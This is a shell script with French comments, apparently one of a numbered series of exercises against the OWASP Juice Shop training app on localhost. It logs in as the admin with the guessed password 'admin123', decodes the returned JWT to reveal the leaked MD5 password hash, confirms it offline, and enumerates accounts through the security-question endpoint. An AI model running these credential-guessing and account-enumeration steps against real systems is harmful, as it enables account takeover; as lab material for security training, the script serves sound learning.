#!/bin/bash
# 08 — mot de passe administrateur faible et énumération des comptes.
set -uo pipefail
B=http://127.0.0.1:3000
TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT

echo "=== Connexion avec le mot de passe deviné ==="
jq -n --arg p 'admin123' '{email:"admin@juice-sh.op",password:$p}' > "$TMP/login.json"
code=$(curl -s -o "$TMP/resp.json" -w '%{http_code}' \
    -H 'Content-Type: application/json' --data @"$TMP/login.json" "$B/rest/user/login")
printf '  admin@juice-sh.op / admin123 : HTTP %s\n' "$code"

TOKEN=$(jq -r '.authentication.token // empty' "$TMP/resp.json")
python3 - "$TOKEN" <<'PY' | sed 's/^/  /'
import base64, json, sys
s = sys.argv[1].split('.')[1]
s += '=' * (-len(s) % 4)
d = json.loads(base64.urlsafe_b64decode(s))['data']
print(f"rôle     : {d['role']}")
print(f"identité : {d['id']} · {d['email']}")
print(f"empreinte: {d['password'][:16]}…")
PY

echo
echo "=== Vérification hors ligne ==="
HASH=$(printf 'admin123' | md5sum | cut -d' ' -f1)
LU=$(jq -r '.authentication.umail // empty' "$TMP/resp.json")
printf '  md5(« admin123 ») : %s…\n' "${HASH:0:16}"
printf '  hash du compte    : %s…\n' "$(jq -r '.authentication.token' "$TMP/resp.json" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq -r '.data.password' | cut -c1-16)"
[ "$HASH" = "$(jq -r '.authentication.token' "$TMP/resp.json" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq -r '.data.password')" ] \
    && echo '  identiques : mot de passe retrouvé sans force brute' \
    || echo '  différents'

echo
echo "=== Énumération par la question secrète ==="
for e in admin@juice-sh.op absent@juice-sh.op; do
    r=$(curl -s "$B/rest/user/security-question?email=$e")
    if [ "$(printf '%s' "$r" | jq '.question // empty')" != "" ]; then
        printf '  %-24s compte existant — question : %s\n' "$e" \
            "$(printf '%s' "$r" | jq -r '.question.question')"
    else
        printf '  %-24s compte inconnu (réponse vide)\n' "$e"
    fi
done
